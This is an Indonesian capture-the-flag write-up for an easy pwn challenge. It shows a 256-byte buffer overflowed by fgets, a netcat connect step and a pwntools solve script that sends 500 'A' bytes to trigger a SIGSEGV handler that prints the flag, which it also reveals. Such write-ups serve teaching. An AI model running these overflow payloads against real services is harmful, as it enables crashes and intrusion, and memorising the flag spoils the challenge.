# Feed me the stack — writeup

**Kategori:** pwn
**Tingkat kesulitan:** easy (100)
**Vuln:** Buffer Overflow → SIGSEGV handler → win() → flag

## Langkah-langkah

1. Buka `feed-me-the-stack.c`. Perhatikan:

   ```c
   char stack[256];
   fgets(stack, 512, stdin);   // baca 512 byte, buffer cuma 256 → overflow!
   ```

2. Connect ke server:

   ```bash
   nc HOST 13370
   ```

3. Kirim tumpukan yang lebih tinggi dari 256, misal 300 karakter `A`.

4. Stack menembus buffer → return address rusak → program meledak
   (SIGSEGV) → handler jalan → `win()` mencetak flag.

## PoC

Jalankan solve.py:

```python
#!/usr/bin/env python3
from pwn import *

exe = ELF("./feed-me-the-stack_patched")
context.binary = exe

# Usage examples:
#   ./exploit.py                → remote (default)
#   ./exploit.py LOCAL          → local process
#   ./exploit.py LOCAL GDB      → local + gdb attach


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r, gdbscript=gdbscript)
    else:
        r = remote("addr", 1337)
    return r


gdbscript = """
# Examples:
# b *main
# b *main+0x123
# ni
# c
continue
""".strip()

# Shortcuts (after io = conn())
s = lambda x: io.send(x)  # send raw bytes
sl = lambda x: io.sendline(x)  # send + \n
sa = lambda x, y: io.sendafter(x, y)  # wait for x → send y
sla = lambda x, y: io.sendlineafter(x, y)  # wait for x → sendline y
ru = lambda x: io.recvuntil(x)  # recv until x (include x)
rv = lambda n: io.recv(n)  # recv exactly n bytes
rl = lambda: io.recvline()  # recv until \n
ra = lambda: io.recvall()  # recv everything left

io = None


def main():
    global io
    io = conn()

    # ────── exploit starts here ──────
    # sla(b'choice: ', b'1')
    # ru(b'leak = ')
    # leak = int(rl().strip(), 16)
    # payload = flat(...)
    # sl(payload)

    payload = b"A" * 500
    sla(b":", payload)

    io.interactive()


if __name__ == "__main__":
    main()
```

## Flag

```
LKS{th3_st4ck_1s_n0t_h1gh_3n0ugh}
```
